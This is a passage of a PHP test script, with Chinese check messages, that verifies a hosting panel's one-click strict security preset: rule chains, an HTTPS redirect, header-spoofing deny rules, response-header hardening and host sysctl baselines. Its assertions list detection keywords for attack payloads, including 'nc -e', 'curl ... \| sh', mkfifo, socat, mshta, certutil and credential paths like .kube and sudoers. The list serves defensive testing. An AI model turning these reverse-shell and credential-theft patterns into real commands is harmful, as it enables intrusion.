	preset_check('非法站点名被拒绝', is_array($r) && empty($r['ok']) && !empty($r['errors']));
	$r = $api->applyToVhost('site1', 'turbo');
	preset_check('未知预设模式被拒绝', is_array($r) && empty($r['ok']));

	/* ── applyAll 汇总 ── */
	$GLOBALS['pf_state'] = array();
	$GLOBALS['pf_calls'] = array();
	$GLOBALS['pf_apicalls'] = array();
	$GLOBALS['pf_vhosts'] = array(array('name' => 'site1'), array('name' => 'site2'), array('name' => '@cdn1'), array('name' => 'site1'));
	$all = $api->applyAll('strict');
	preset_check('applyAll 忽略 CDN/空名并去重，2 个站点全部成功',
		is_array($all) && !empty($all['success']) && intval($all['total']) === 2
		&& intval($all['sites_ok']) === 2 && intval($all['sites_failed']) === 0);
	preset_check('applyAll 汇总 34 项新应用',
		intval($all['features_applied']) === 34 && intval($all['features_skipped']) === 0);
	$all2 = $api->applyAll('strict');
	preset_check('applyAll 再次执行幂等 34 项 skipped',
		is_array($all2) && !empty($all2['success'])
		&& intval($all2['features_applied']) === 0 && intval($all2['features_skipped']) === 34);

	$GLOBALS['pf_vhosts'] = false;
	$allBad = $api->applyAll('strict');
	preset_check('站点列表读取失败时 applyAll 返回失败', is_array($allBad) && empty($allBad['success']));

	/* ── 新建站点自动套用 ── */
	$GLOBALS['pf_state'] = array();
	$GLOBALS['pf_calls'] = array();
	$GLOBALS['pf_setting_mode'] = '';
	$freshOff = $api->applyForNewVhost('site3');
	preset_check('未启用预设时新站点不套用',
		is_array($freshOff) && empty($freshOff['enabled']) && count($GLOBALS['pf_calls']) === 0);
	$GLOBALS['pf_setting_mode'] = 'strict';
	$freshOn = $api->applyForNewVhost('site3');
	preset_check('预设 strict 时新站点自动套用',
		is_array($freshOn) && !empty($freshOn['enabled']) && !empty($freshOn['ok'])
		&& !empty($freshOn['changed']));

	/* ── 开启 SSL 端口时写入 HTTP→HTTPS 强制跳转（防明文关键词阻断/劫持）── */
	$GLOBALS['pf_state'] = array();
	$GLOBALS['pf_calls'] = array();
	$GLOBALS['pf_apicalls'] = array();
	$GLOBALS['pf_port'] = '80s';
	$sslRes = $api->applyToVhost('sitessl', 'strict');
	$sslRedirect = isset($GLOBALS['pf_state']['sitessl']['chains']['BEGIN']['secpreset_https_redirect_v1'])
		? $GLOBALS['pf_state']['sitessl']['chains']['BEGIN']['secpreset_https_redirect_v1'] : null;
	preset_check('启用 SSL 端口时写入 mark_url_rewrite 301 强制 HTTPS 跳转',
		is_array($sslRes) && !empty($sslRes['ok']) && !empty($sslRes['changed'])
		&& is_array($sslRedirect) && $sslRedirect['arr']['action'] === 'continue'
		&& isset($sslRedirect['models']['mark_url_rewrite'])
		&& $sslRedirect['models']['mark_url_rewrite']['url'] === '^http://(.*)$'
		&& $sslRedirect['models']['mark_url_rewrite']['dst'] === 'https://$1'
		&& intval($sslRedirect['models']['mark_url_rewrite']['code']) === 301
		&& intval($sslRedirect['models']['mark_url_rewrite']['nc']) === 1);
	$GLOBALS['pf_port'] = '';
	$GLOBALS['pf_apicalls'] = array();
	$sslOff = $api->applyToVhost('sitessl', 'strict');
	preset_check('关闭 SSL 端口后自动清理旧 HTTP→HTTPS 跳转链避免误伤',
		is_array($sslOff) && !empty($sslOff['ok']) && !empty($sslOff['changed'])
		&& !isset($GLOBALS['pf_state']['sitessl']['chains']['BEGIN']['secpreset_https_redirect_v1'])
		&& count($GLOBALS['pf_apicalls']) === 1);

	/* ── 预设版本升级迁移：已有旧链但缺版本标记时原子 editChain 刷新内容 ── */
	$GLOBALS['pf_state'] = array();
	$GLOBALS['pf_calls'] = array();
	$GLOBALS['pf_apicalls'] = array();
	$GLOBALS['pf_port'] = '';
	$up1 = $api->applyToVhost('siteup', 'strict');
	unset($GLOBALS['pf_state']['siteup']['chains']['!sec_preset_meta']['secpreset_version_v1']);
	$GLOBALS['pf_state']['siteup|response']['chains']['BEGIN']['secpreset_resp_hardening_v1']['models'] = array(
		'mark_remove_header#server' => array('attr' => 'Server', 'val' => '.*'),
	);
	$GLOBALS['pf_state']['siteup']['chains']['!sec_preset_deny']['secpreset_path_guard_v1']['models']['acl_reg_path']['path'] = 'old';
	$GLOBALS['pf_calls'] = array();
	$GLOBALS['pf_apicalls'] = array();
	$up2 = $api->applyToVhost('siteup', 'strict');
	$upEdits = array();
	foreach ($GLOBALS['pf_calls'] as $call) {
		if ($call['method'] === 'editChain') {
			$upEdits[] = $call['args'][0] . ':' . (isset($call['args'][1]['name']) ? $call['args'][1]['name'] : '');
		}
	}
	$upHard = isset($GLOBALS['pf_state']['siteup|response']['chains']['BEGIN']['secpreset_resp_hardening_v1']['models'])
		? $GLOBALS['pf_state']['siteup|response']['chains']['BEGIN']['secpreset_resp_hardening_v1']['models'] : array();
	$upPath = isset($GLOBALS['pf_state']['siteup']['chains']['!sec_preset_deny']['secpreset_path_guard_v1']['models']['acl_reg_path']['path'])
		? $GLOBALS['pf_state']['siteup']['chains']['!sec_preset_deny']['secpreset_path_guard_v1']['models']['acl_reg_path']['path'] : '';
	$upSync = 0;
	foreach ($GLOBALS['pf_apicalls'] as $a) {
		if ($a[0] === 'vhost' && $a[1] === 'updateVhostSyncseq' && $a[2] === array('siteup')) {
			++$upSync;
		}
	}
	preset_check('已有旧链缺少版本标记时通过 editChain 自动刷新规则内容',
		is_array($up1) && !empty($up1['ok'])
		&& is_array($up2) && !empty($up2['ok']) && !empty($up2['changed'])
		&& in_array('BEGIN:secpreset_resp_hardening_v1', $upEdits, true)
		&& in_array('!sec_preset_deny:secpreset_path_guard_v1', $upEdits, true)
		&& isset($upHard['mark_remove_header#aspnet'], $upHard['mark_remove_header#generator'])
		&& strpos($upPath, '%2e%2e') !== false
		&& isset($GLOBALS['pf_state']['siteup']['chains']['!sec_preset_meta']['secpreset_version_v1'])
		&& $upSync === 1);
	$GLOBALS['pf_calls'] = array();
	$GLOBALS['pf_apicalls'] = array();
	$up3 = $api->applyToVhost('siteup', 'strict');
	$upWrites = 0;
	foreach ($GLOBALS['pf_calls'] as $call) {
		if (in_array($call['method'], array('addChain', 'editChain', 'delChainByName'), true)) {
			++$upWrites;
		}
	}
	preset_check('版本刷新后再次应用恢复幂等零写入/零同步且 17 项 skipped',
		is_array($up3) && !empty($up3['ok']) && empty($up3['changed'])
		&& count(array_keys($up3['features'], 'skipped', true)) === 17
		&& $upWrites === 0 && count($GLOBALS['pf_apicalls']) === 0);

	/* 版本号固定 V1：规则代码变化仅指纹链缺失时也应刷新既有链 */
	$GLOBALS['pf_state'] = array();
	$GLOBALS['pf_calls'] = array();
	$GLOBALS['pf_apicalls'] = array();
	$GLOBALS['pf_port'] = '';
	$fpName = method_exists($api, 'rulesMetaName') ? strval($api->rulesMetaName()) : '';
	$fp1 = $api->applyToVhost('sitefp', 'strict');
	$fp2 = null;
	$fpEdits = array();
	$fpPath = '';
	if ($fpName !== '') {
		unset($GLOBALS['pf_state']['sitefp']['chains']['!sec_preset_meta'][$fpName]);
		$GLOBALS['pf_state']['sitefp']['chains']['!sec_preset_deny']['secpreset_path_guard_v1']['models']['acl_reg_path']['path'] = 'old';
		$GLOBALS['pf_calls'] = array();
		$GLOBALS['pf_apicalls'] = array();
		$fp2 = $api->applyToVhost('sitefp', 'strict');
		foreach ($GLOBALS['pf_calls'] as $call) {
			if ($call['method'] === 'editChain') {
				$fpEdits[] = $call['args'][0] . ':' . (isset($call['args'][1]['name']) ? $call['args'][1]['name'] : '');
			}
		}
		$fpPath = isset($GLOBALS['pf_state']['sitefp']['chains']['!sec_preset_deny']['secpreset_path_guard_v1']['models']['acl_reg_path']['path'])
			? $GLOBALS['pf_state']['sitefp']['chains']['!sec_preset_deny']['secpreset_path_guard_v1']['models']['acl_reg_path']['path'] : '';
	}
	preset_check('固定版本 V1 下规则指纹缺失自动 editChain 刷新',
		is_array($fp1) && !empty($fp1['ok'])
		&& is_array($fp2) && !empty($fp2['ok']) && !empty($fp2['changed'])
		&& in_array('!sec_preset_deny:secpreset_path_guard_v1', $fpEdits, true)
		&& strpos($fpPath, '%2e%2e') !== false
		&& $fpName !== ''
		&& isset($GLOBALS['pf_state']['sitefp']['chains']['!sec_preset_meta'][$fpName])
		&& isset($GLOBALS['pf_state']['sitefp']['chains']['!sec_preset_meta']['secpreset_version_v1']));
}

/* ── 后台/模板/建站/宿主脚本接线 ── */
$ctl = (string) @file_get_contents($web . '/admin/control/security.ctl.php');
preset_check('后台安全控制器提供 applyPreset 且强制 POST/释放会话锁',
	strpos($ctl, 'public function applyPreset(') !== false
	&& strpos($ctl, "'secpreset', 'applyAll'") !== false
	&& preg_match('/applyPreset\(\).*?require_post\(\);/s', $ctl) === 1
	&& preg_match('/applyPreset\(\).*?ep_session_release_lock\(\);/s', $ctl) === 1);
preset_check('后台预设保存 mode/time 并用 addMany',
	strpos($ctl, 'security_preset_mode') !== false
	&& strpos($ctl, 'security_preset_time') !== false
	&& strpos($ctl, "'addMany'") !== false);
$tpl = (string) @file_get_contents($web . '/admin/view/default/security/add.html');
preset_check('安全页提供一键严格防御默认按钮与 CSRF 隐藏域',
	strpos($tpl, 'a=applyPreset') !== false
	&& strpos($tpl, 'value="strict"') !== false
	&& strpos($tpl, '一键开启严格防御') !== false
	&& strpos($tpl, '{{$csrf_field}}') !== false);
preset_check('安全页文案说明参数污染/方法覆盖头/Cookie 防缓存增强',
	strpos($tpl, '参数污染') !== false
	&& strpos($tpl, 'X-HTTP-Method-Override') !== false
	&& strpos($tpl, 'Cookie') !== false);
preset_check('安全页文案说明防屏蔽/抗劫持与路径穿越污染防护',
	strpos($tpl, '防屏蔽') !== false
	&& strpos($tpl, 'HSTS') !== false
	&& strpos($tpl, '路径穿越') !== false
	&& strpos($tpl, 'Server') !== false);
preset_check('安全页文案说明漏洞利用载荷扫描与点击劫持防护',
	strpos($tpl, 'JNDI') !== false
	&& strpos($tpl, 'php://') !== false
	&& strpos($tpl, 'X-Frame-Options') !== false
	&& strpos($tpl, 'actuator') !== false);
preset_check('安全页文案说明 Authorization 缓存绕过与 allow-new-zones 加固',
	strpos($tpl, 'Authorization') !== false
	&& strpos($tpl, 'allow-new-zones') !== false);
preset_check('安全页文案说明 X-Forwarded-Proto 校验与 DNS server-id 隐藏',
	strpos($tpl, 'X-Forwarded-Proto') !== false
	&& strpos($tpl, 'server-id') !== false);
preset_check('安全页文案说明 WebDAV 方法拦截与 NoSQL/CRLF 载荷覆盖',
	strpos($tpl, 'PROPFIND') !== false
	&& strpos($tpl, 'NoSQL') !== false
	&& strpos($tpl, 'CRLF') !== false);
preset_check('安全页文案说明本轮扩展利用载荷/污染头/新响应头与 DNS 抗污染',
	strpos($tpl, 'Spring4Shell') !== false
	&& strpos($tpl, 'Shellshock') !== false
	&& strpos($tpl, 'X-Original-URI') !== false
	&& strpos($tpl, 'X-XSS-Protection') !== false
	&& strpos($tpl, 'Permitted-Cross-Domain') !== false
	&& strpos($tpl, 'allow-notify') !== false
	&& strpos($tpl, 'empty-zones-enable') !== false);
preset_check('安全页文案说明 SpEL/SSRF 与 X-Forwarded-Port/PATH_INFO 编码绕过加固',
	strpos($tpl, 'SpEL') !== false
	&& strpos($tpl, 'gopher://') !== false
	&& strpos($tpl, 'X-Forwarded-Port') !== false
	&& strpos($tpl, '%u002f') !== false);
preset_check('安全页文案说明 Log4j 混淆/SSRF 协议与 X-Forwarded-Scheme/Ssl 校验',
	strpos($tpl, '::-j') !== false
	&& strpos($tpl, 'certutil') !== false
	&& strpos($tpl, 'X-Forwarded-Scheme') !== false
	&& strpos($tpl, 'X-Forwarded-Ssl') !== false
	&& strpos($tpl, 'X-Original-Proto') !== false
	&& strpos($tpl, '%e3%80%82') !== false);
preset_check('安全页文案说明 SQL 注释混淆/PATH_INFO 扩展后缀/前缀校验',
	strpos($tpl, '/**/') !== false
	&& strpos($tpl, 'pht/phtm/phps') !== false
	&& strpos($tpl, 'X-Forwarded-Prefix') !== false
	&& strpos($tpl, 'glob://') !== false);
preset_check('安全页文案说明 X-Forwarded-Protocol/X-Original-Method 与 SSTI/反序列化载荷',
	strpos($tpl, 'X-Forwarded-Protocol') !== false
	&& strpos($tpl, 'X-Original-Method') !== false
	&& strpos($tpl, 'FreeMarker') !== false
	&& strpos($tpl, 'ProcessBuilder') !== false
	&& strpos($tpl, '....//') !== false);
preset_check('安全页文案说明 .NET/Fastjson/docker.sock/IMDSv6 与 .kube/.docker 凭据拦截',
	strpos($tpl, 'BinaryFormatter') !== false
	&& strpos($tpl, 'TemplatesImpl') !== false
	&& strpos($tpl, 'docker.sock') !== false
	&& strpos($tpl, 'fd00:ec2::254') !== false
	&& strpos($tpl, '.kube') !== false
	&& strpos($tpl, '.docker') !== false
	&& strpos($tpl, '%c0%80') !== false);
preset_check('安全页文案说明 Webshell/pickle/三重编码/WEB-INF 与 X-Original-Scheme',
	strpos($tpl, 'Webshell') !== false
	&& strpos($tpl, 'pickle') !== false
	&& strpos($tpl, '%25252f') !== false
	&& strpos($tpl, 'WEB-INF') !== false
	&& strpos($tpl, 'X-Original-Scheme') !== false);
preset_check('安全页文案说明扩展扫描器 UA 与 shell -c/nc -e/管道下载载荷',
	strpos($tpl, 'katana') !== false
	&& strpos($tpl, 'httpx') !== false
	&& strpos($tpl, 'nc -e') !== false
	&& strpos($tpl, 'curl ... | sh') !== false);
preset_check('安全页文案说明 socat/LOLBins/error_log 与 Front-End-Https 校验',
	strpos($tpl, 'socat') !== false
	&& strpos($tpl, 'mshta') !== false
	&& strpos($tpl, 'Front-End-Https') !== false
	&& strpos($tpl, 'error_log') !== false);
preset_check('安全页文案说明版本注释 SQL/CRLF 头注入/PowerShell -c 与配置文件暴露',
	strpos($tpl, 'nginx.conf') !== false
	&& strpos($tpl, 'PowerShell -c') !== false
	&& strpos($tpl, '%0a') !== false
	&& strpos($tpl, '/*!50000') !== false);
preset_check('安全页文案说明 X-Forwarded-Path/X-Real-IP/X-Forwarded-Server 与 Permissions-Policy',
	strpos($tpl, 'X-Forwarded-Path') !== false
	&& strpos($tpl, 'X-Real-IP') !== false
	&& strpos($tpl, 'X-Forwarded-Server') !== false
	&& strpos($tpl, 'Permissions-Policy') !== false
	&& strpos($tpl, 'aced0005') !== false
	&& strpos($tpl, '7*7') !== false
	&& strpos($tpl, 'kubernetes') !== false
	&& strpos($tpl, 'X-Forwarded-For 非法地址校验') !== false
	&& strpos($tpl, 'containerd.sock') !== false
	&& strpos($tpl, 'crio.sock') !== false
	&& strpos($tpl, 'H4sIA') !== false
	&& strpos($tpl, 'frame-ancestors') !== false
	&& strpos($tpl, 'SQLite') !== false
	&& strpos($tpl, 'Forwarded 转发头') !== false
	&& strpos($tpl, 'mkfifo') !== false
	&& strpos($tpl, '%u0000') !== false
	&& strpos($tpl, 'Cross-Origin-Opener-Policy') !== false
	&& strpos($tpl, 'Fastjson @type') !== false
	&& strpos($tpl, '__proto__') !== false
	&& strpos($tpl, 'wp-config.php') !== false
	&& strpos($tpl, 'storage/logs') !== false
	&& strpos($tpl, 'COPY/MOVE') !== false
	&& strpos($tpl, 'dynamic-proxy') !== false
	&& strpos($tpl, 'Host 语法') !== false
	&& strpos($tpl, 'X-Client-IP') !== false
	&& strpos($tpl, 'zsh_history') !== false
	&& strpos($tpl, 'X-Original-Path') !== false
	&& strpos($tpl, 'BCEL') !== false
	&& strpos($tpl, 'sudoers') !== false
	&& strpos($tpl, 'svc/axd') !== false
	&& strpos($tpl, 'sftp.json') !== false
	&& strpos($tpl, 'REPORT/SEARCH/ACL') !== false
	&& strpos($tpl, 'X-Backend-Server') !== false
	&& strpos($tpl, 'X-Forwarded-Uri') !== false);
preset_check('安全页文案说明 ssh_host/ssl private/ConvertedClosure 与 X-Original-Domain/缓存拓扑头',
	strpos($tpl, 'ssh_host') !== false
	&& strpos($tpl, '/etc/ssl/private') !== false
	&& strpos($tpl, 'ConvertedClosure') !== false
	&& strpos($tpl, 'SerializableTypeWrapper') !== false
	&& strpos($tpl, 'X-Original-Domain') !== false
	&& strpos($tpl, 'X-Cache-Lookup') !== false);
preset_check('安全页文案说明 X-Envoy-Original-Path/X-Original-Request-URI/缓存拓扑头与新增暴露项',
	strpos($tpl, 'X-Envoy-Original-Path') !== false
	&& strpos($tpl, 'X-Original-Request-URI') !== false
	&& strpos($tpl, 'X-Cache-Status') !== false
	&& strpos($tpl, 'X-Upstream-Addr') !== false
	&& strpos($tpl, 'sshd_config') !== false
	&& strpos($tpl, 'actuator/gateway') !== false
	&& strpos($tpl, 'BadAttributeValueExpException') !== false
	&& strpos($tpl, 'tftp://') !== false);
preset_check('安全页文案说明 PURGE/BAN/X-Forwarded-Method/interest-cohort/备份归档与新反序列化拦截',
	strpos($tpl, 'PURGE/BAN') !== false
	&& strpos($tpl, 'X-Forwarded-Method') !== false
	&& strpos($tpl, 'interest-cohort=()') !== false
	&& strpos($tpl, 'backup.zip') !== false
	&& strpos($tpl, 'unserialize') !== false
	&& strpos($tpl, 'JtaTransactionManager') !== false);
preset_check('安全页文案说明 CDN 边缘 SQL 扫描/X-Forwarded-Context/_ignition 与 fscan/Thymeleaf',
	strpos($tpl, 'X-Forwarded-Context') !== false
	&& strpos($tpl, 'X-Script-Name') !== false
	&& strpos($tpl, '_ignition/execute-solution') !== false
	&& strpos($tpl, 'fscan') !== false
	&& strpos($tpl, 'Thymeleaf') !== false
	&& strpos($tpl, 'CDN 边缘 SQL 注入') !== false);
$vhostApi = (string) @file_get_contents($web . '/framework/api/vhost.api.php');
preset_check('建站成功后按预设自动套用（失败不阻断建站）',
	strpos($vhostApi, "'secpreset', 'applyForNewVhost'") !== false
	&& strpos($vhostApi, 'catch (Throwable') !== false);
$securitySh = (string) @file_get_contents($root . '/security.sh');
$libSecurity = (string) @file_get_contents($root . '/lib/security.sh');
preset_check('宿主 security.sh 支持 --preset 预设参数',
	strpos($securitySh, '--preset') !== false);
preset_check('宿主严格基线包含 DDoS/CC 连接与 SYN 队列加固',
	strpos($libSecurity, 'net.ipv4.tcp_max_syn_backlog = 4096') !== false
	&& strpos($libSecurity, 'net.core.somaxconn = 4096') !== false
	&& strpos($libSecurity, 'net.ipv4.tcp_synack_retries = 2') !== false);
preset_check('宿主严格基线包含 ARP 欺骗/代理 ARP 抗污染加固',
	strpos($libSecurity, 'net.ipv4.conf.all.arp_ignore = 1') !== false
	&& strpos($libSecurity, 'net.ipv4.conf.all.arp_announce = 2') !== false
	&& strpos($libSecurity, 'net.ipv4.conf.all.proxy_arp = 0') !== false);
preset_check('宿主严格基线包含共享目录 FIFO/普通文件篡改防护',
	strpos($libSecurity, 'fs.protected_fifos = 2') !== false
	&& strpos($libSecurity, 'fs.protected_regular = 2') !== false);
preset_check('宿主严格基线包含非特权 BPF 禁用与 TCP Challenge ACK 限制防信息泄露',
	strpos($libSecurity, 'kernel.unprivileged_bpf_disabled = 1') !== false
	&& strpos($libSecurity, 'net.ipv4.tcp_challenge_ack_limit = 1000') !== false);
preset_check('宿主严格基线包含 BPF JIT 硬化与禁用非特权 userfaultfd',
	strpos($libSecurity, 'net.core.bpf_jit_harden = 2') !== false
	&& strpos($libSecurity, 'vm.unprivileged_userfaultfd = 0') !== false);
preset_check('宿主严格基线限制 ptrace/perf/空指针映射降低提权与内存窃取面',
	strpos($libSecurity, 'kernel.yama.ptrace_scope = 1') !== false
	&& strpos($libSecurity, 'kernel.perf_event_paranoid = 3') !== false
	&& strpos($libSecurity, 'vm.mmap_min_addr = 65536') !== false);
preset_check('宿主严格基线禁用非特权 io_uring 降低内核攻击面',
	strpos($libSecurity, 'kernel.io_uring_disabled = 1') !== false);
preset_check('宿主严格基线将 core dump 指向 /dev/null 防凭据泄露与磁盘耗尽',
	strpos($libSecurity, 'kernel.core_pattern = /dev/null') !== false);
preset_check('宿主安全体检审计 SSH PermitUserEnvironment 风险',
	strpos($libSecurity, 'permituserenvironment') !== false
	&& strpos($libSecurity, 'SSH 允许用户环境配置') !== false);
preset_check('宿主安全体检审计 SSH PermitTunnel/GatewayPorts 转发风险',
	strpos($libSecurity, 'permittunnel') !== false
	&& strpos($libSecurity, 'gatewayports') !== false
	&& strpos($libSecurity, 'SSH 允许隧道转发') !== false
	&& strpos($libSecurity, 'SSH GatewayPorts') !== false);
preset_check('宿主安全体检审计 SSH X11Forwarding 风险',
	strpos($libSecurity, 'x11forwarding') !== false
	&& strpos($libSecurity, 'SSH 开启 X11 转发') !== false);
preset_check('宿主安全体检审计 SSH MaxAuthTries 过高风险',
	strpos($libSecurity, 'maxauthtries') !== false
	&& strpos($libSecurity, 'SSH MaxAuthTries') !== false);
preset_check('宿主安全体检审计 SSH KbdInteractiveAuthentication 风险',
	strpos($libSecurity, 'kbdinteractiveauthentication') !== false
	&& strpos($libSecurity, 'SSH 开启键盘交互认证') !== false);
preset_check('宿主安全体检审计 SSH Agent/HostbasedAuthentication/IgnoreRhosts 风险',
	strpos($libSecurity, 'allowagentforwarding') !== false
	&& strpos($libSecurity, 'hostbasedauthentication') !== false
	&& strpos($libSecurity, 'ignorerhosts') !== false
	&& strpos($libSecurity, 'SSH 开启 Agent 转发') !== false
	&& strpos($libSecurity, 'SSH 开启 HostbasedAuthentication') !== false
	&& strpos($libSecurity, 'SSH IgnoreRhosts 已关闭') !== false);
preset_check('宿主严格基线补充共享介质重定向/免费 ARP 接受与 IPv6 火星包记录',
	strpos($libSecurity, 'net.ipv4.conf.all.shared_media = 0') !== false
	&& strpos($libSecurity, 'net.ipv4.conf.default.shared_media = 0') !== false
	&& strpos($libSecurity, 'net.ipv4.conf.all.arp_accept = 0') !== false
	&& strpos($libSecurity, 'net.ipv4.conf.default.arp_accept = 0') !== false
	&& strpos($libSecurity, 'net.ipv6.conf.all.log_martians = 1') !== false
	&& strpos($libSecurity, 'net.ipv6.conf.default.log_martians = 1') !== false);
preset_check('宿主严格基线禁用 TTY line discipline 自动加载与旧版 TIOCSTI 注入',
	strpos($libSecurity, 'dev.tty.ldisc_autoload = 0') !== false
	&& strpos($libSecurity, 'dev.tty.legacy_tiocsti = 0') !== false);
preset_check('宿主安全体检审计 SSH MaxSessions 过大风险',
	strpos($libSecurity, 'maxsessions') !== false
	&& strpos($libSecurity, 'SSH MaxSessions') !== false);
$mk = (string) @file_get_contents($root . '/Makefile');
preset_check('Makefile 提供 security-preset 一键入口',
	strpos($mk, 'security-preset:') !== false);

$deepPoison = array(
	'secpreset_poison_xfwduser_v1' => 'X-Forwarded-User',
	'secpreset_poison_xremoteuser_v1' => 'X-Remote-User',
	'secpreset_poison_xauthuser_v1' => 'X-Authenticated-User',
	'secpreset_poison_xwebauth_v1' => 'X-WEBAUTH-USER',
	'secpreset_poison_xclientcert_v1' => 'X-Forwarded-Client-Cert',
	'secpreset_poison_xsslclient_v1' => 'X-SSL-Client-S-DN',
	'secpreset_poison_xauthuserhdr_v1' => 'X-Auth-User',
	'secpreset_poison_xauthrequser_v1' => 'X-Auth-Request-User',
	'secpreset_poison_xfwdemail_v1' => 'X-Forwarded-Email',
	'secpreset_poison_xfwdpref_v1' => 'X-Forwarded-Preferred-Username',
	'secpreset_poison_xoriginip_v1' => 'X-Originating-IP',
	'secpreset_poison_xremoteip_v1' => 'X-Remote-IP',
	'secpreset_poison_xremoteaddr_v1' => 'X-Remote-Addr',
	'secpreset_poison_xproxyuserip_v1' => 'X-ProxyUser-Ip',
	'secpreset_poison_xorigfwd_v1' => 'X-Original-Forwarded-For',
);
$deepPoisonOk = true;
foreach ($deepPoison as $cname => $hname) {
	if (!isset($chains[$cname]) || $chains[$cname]['table'] !== '!sec_preset_deny'
		|| $chains[$cname]['arr']['action'] !== 'deny'
		|| !isset($chains[$cname]['models']['acl_header'])
		|| $chains[$cname]['models']['acl_header']['header'] !== $hname
		|| intval($chains[$cname]['models']['acl_header']['regex']) !== 1
		|| $chains[$cname]['models']['acl_header']['val'] !== '.*') {
		$deepPoisonOk = false;
	}
}
preset_check('新增认证伪造/客户端证书伪造头拦截链（Web 请求侧）', $deepPoisonOk);
preset_check('响应加固新增 CORP/CSP object-src 与代理指纹剥离',
	is_array($hardChain)
	&& isset($hardChain['models']['mark_add_header#corp'], $hardChain['models']['mark_remove_header#via'],
		$hardChain['models']['mark_remove_header#appctx'], $hardChain['models']['mark_remove_header#envoytime'])
	&& $hardChain['models']['mark_add_header#corp']['attr'] === 'Cross-Origin-Resource-Policy'
	&& $hardChain['models']['mark_add_header#corp']['val'] === 'same-site'
	&& $hardChain['models']['mark_remove_header#via']['attr'] === 'Via'
	&& $hardChain['models']['mark_remove_header#appctx']['attr'] === 'X-Application-Context'
	&& $hardChain['models']['mark_remove_header#envoytime']['attr'] === 'X-Envoy-Upstream-Service-Time'
	&& $hardChain['models']['mark_remove_header#pagespeed']['attr'] === 'X-Page-Speed'
	&& $hardChain['models']['mark_remove_header#modpagespeed']['attr'] === 'X-Mod-Pagespeed'
	&& $hardChain['models']['mark_remove_header#backend']['attr'] === 'X-Backend'
	&& $hardChain['models']['mark_remove_header#sourcefiles']['attr'] === 'X-SourceFiles'
	&& $hardChain['models']['mark_remove_header#servertiming']['attr'] === 'Server-Timing'
	&& $hardChain['models']['mark_remove_header#xexception']['attr'] === 'X-Exception'
	&& $hardChain['models']['mark_remove_header#xexceptionmsg']['attr'] === 'X-Exception-Message'
	&& $hardChain['models']['mark_remove_header#xstacktrace']['attr'] === 'X-Stacktrace'
	&& $hardChain['models']['mark_remove_header#xstacktrace2']['attr'] === 'X-Stack-Trace'
	&& $hardChain['models']['mark_remove_header#xdebug']['attr'] === 'X-Debug'
	&& $hardChain['models']['mark_remove_header#xdebugmsg']['attr'] === 'X-Debug-Message'
	&& strpos($hardChain['models']['mark_add_header#permissions']['val'], 'serial=()') !== false
	&& strpos($hardChain['models']['mark_add_header#permissions']['val'], 'bluetooth=()') !== false
	&& strpos($hardChain['models']['mark_add_header#permissions']['val'], 'identity-credentials-get=()') !== false
	&& strpos($hardChain['models']['mark_add_header#permissions']['val'], 'otp-credentials=()') !== false
	&& strpos($hardChain['models']['mark_add_header#csp']['val'], "object-src 'none'") !== false
	&& strpos($hardChain['models']['mark_add_header#csp']['val'], 'upgrade-insecure-requests') !== false
	&& strpos($hardChain['models']['mark_add_header#csp']['val'], 'block-all-mixed-content') !== false);
preset_check('部署暴露防护链新增私钥/证书/密钥库扩展拦截',
	is_array($exposeGuard)
	&& isset($exposeGuard['models']['acl_reg_path']['path'])
	&& strpos($exposeGuard['models']['acl_reg_path']['path'], 'key|pem|p12|pfx|jks|keystore|kdbx|ovpn|ppk|mobileconfig') !== false);
$round133Hard = array(
	'mark_remove_header#xdebugtrace' => 'X-Debug-Trace',
	'mark_remove_header#xexceptiontrace' => 'X-Exception-Trace',
	'mark_remove_header#xerrorstack' => 'X-Error-Stack',
	'mark_remove_header#xphperror' => 'X-Php-Error',
	'mark_remove_header#xphperrormsg' => 'X-Php-Error-Message',
	'mark_remove_header#xphperrorfile' => 'X-Php-Error-File',
	'mark_remove_header#xphperrorline' => 'X-Php-Error-Line',
);
$round133HardOk = is_array($hardChain);
foreach ($round133Hard as $key => $attr) {
	if (!$round133HardOk
		|| !isset($hardChain['models'][$key])
		|| $hardChain['models'][$key]['attr'] !== $attr
		|| $hardChain['models'][$key]['val'] !== '.*') {
		$round133HardOk = false;
	}
}
preset_check('响应链剥离调试堆栈/PHP 错误详情补充头', $round133HardOk);

$round134Poison = array(
	'secpreset_poison_remoteuser_v1' => 'Remote-User',
	'secpreset_poison_remoteemail_v1' => 'Remote-Email',
	'secpreset_poison_remotegroups_v1' => 'Remote-Groups',
	'secpreset_poison_xauthreqrefresh_v1' => 'X-Auth-Request-Refresh-Token',
	'secpreset_poison_xfwdrefresh_v1' => 'X-Forwarded-Refresh-Token',
);
$round134PoisonOk = true;
foreach ($round134Poison as $cname => $hname) {
	if (!isset($chains[$cname]) || $chains[$cname]['table'] !== '!sec_preset_deny'
		|| $chains[$cname]['arr']['action'] !== 'deny'
		|| !isset($chains[$cname]['models']['acl_header'])
		|| $chains[$cname]['models']['acl_header']['header'] !== $hname
		|| intval($chains[$cname]['models']['acl_header']['regex']) !== 1
		|| $chains[$cname]['models']['acl_header']['val'] !== '.*') {
		$round134PoisonOk = false;
	}
}
preset_check('新增认证代理身份/刷新令牌伪造头拦截链（Web 请求侧）', $round134PoisonOk);

$round134IpHeaders = array(
	'secpreset_poison_trueclientip_v1' => 'True-Client-IP',
	'secpreset_poison_cfconnectingip_v1' => 'CF-Connecting-IP',
	'secpreset_poison_fastlyclientip_v1' => 'Fastly-Client-IP',
	'secpreset_poison_xclusterclientip_v1' => 'X-Cluster-Client-IP',
);
$round134IpOk = true;
foreach ($round134IpHeaders as $cname => $hname) {
	if (!isset($chains[$cname])
		|| $chains[$cname]['arr']['action'] !== 'deny'
		|| !isset($chains[$cname]['models']['acl_header#present'], $chains[$cname]['models']['acl_header#allow'])
		|| $chains[$cname]['models']['acl_header#present']['header'] !== $hname
		|| $chains[$cname]['models']['acl_header#allow']['header'] !== $hname
		|| intval($chains[$cname]['models']['acl_header#allow']['revers']) !== 1
		|| strpos($chains[$cname]['models']['acl_header#allow']['val'], '^') !== 0
		|| strpos($chains[$cname]['models']['acl_header#allow']['val'], '[[:space:]]*') === false) {
		$round134IpOk = false;
	}
}
preset_check('CDN/云网关客户端 IP 头（True-Client-IP/CF-Connecting-IP/Fastly-Client-IP/X-Cluster-Client-IP）合法性校验', $round134IpOk);

$round134Hard = array(
	'mark_remove_header#xdebuginfo' => 'X-Debug-Info',
	'mark_remove_header#xdebugid' => 'X-Debug-Id',
	'mark_remove_header#xdebugdata' => 'X-Debug-Data',
	'mark_remove_header#xphpversion' => 'X-Php-Version',
	'mark_remove_header#xphpsapi' => 'X-Php-Sapi',
